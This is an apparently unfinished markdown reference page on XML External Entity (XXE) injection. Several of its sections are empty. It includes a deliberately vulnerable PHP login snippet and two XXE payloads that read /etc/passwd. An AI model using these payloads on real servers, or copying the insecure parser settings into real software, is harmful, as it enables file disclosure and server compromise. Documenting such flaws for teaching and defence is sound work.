> An XML External Entity attack is a type of attack against an application that parses XML input. This attack occurs when XML input containing a reference to an external entity is processed by a weakly configured XML parser.
___

## Index

- [Explanation](#explanation)
- [Risk Matrix](#risk-matrix)
- [Exploitations](#exploitations)
- [Fixes](#fixes)
    - [Code Snippets](#code-snippets)
- [Resources Over Web](#resources)
- [To do list](#to-do)

___

## Explanation<a name="explanation"></a>



---

## Risk Matrix<a name="risk-matrix"></a>

- XML external entity (XXE) injection is a severe vulnerability, so depending on the possible impact it can be considered as High risk or even Critical (especially if OS command execution can be achieved).

---

## Exploitations<a name="exploitations"></a>

- An attacker can escalate an XXE attack to compromise the underlying server or other back-end infrastructure, by leveraging the XXE vulnerability to perform server-side request forgery (SSRF) attacks.

---

## Fixes<a name="fixes"></a>



### Code Snippets<a name="code-snippets"></a>

### Examples explaining vulnerability - consider the following code

```php
<?php     
libxml_disable_entity_loader (false);
$xmlfile = file_get_contents('php://input');
$dom = new DOMDocument();
$dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);
$creds = simplexml_import_dom($dom);
$user = $creds->user;
$pass = $creds->pass;
echo "You have logged in as user $user";
```

#### Example-1: This code will introduce vulnerability as 

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
<creds>
    <user>&xxe;</user>
    <pass>mypass</pass>
</creds>
```

#### Example-2: As keyword `SYSTEM`, `PUBLIC` also allows to read the files

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ELEMENT foo ANY >
<!ENTITY xxe PUBLIC 'text' "file:///etc/passwd" >]>
<creds>
    <user>&xxe;</user>
    <pass>mypass</pass>
</creds>
```

---
## Resources Over Web<a name="resources"></a>



---

## To do list<a name="to-do"></a>

TBD
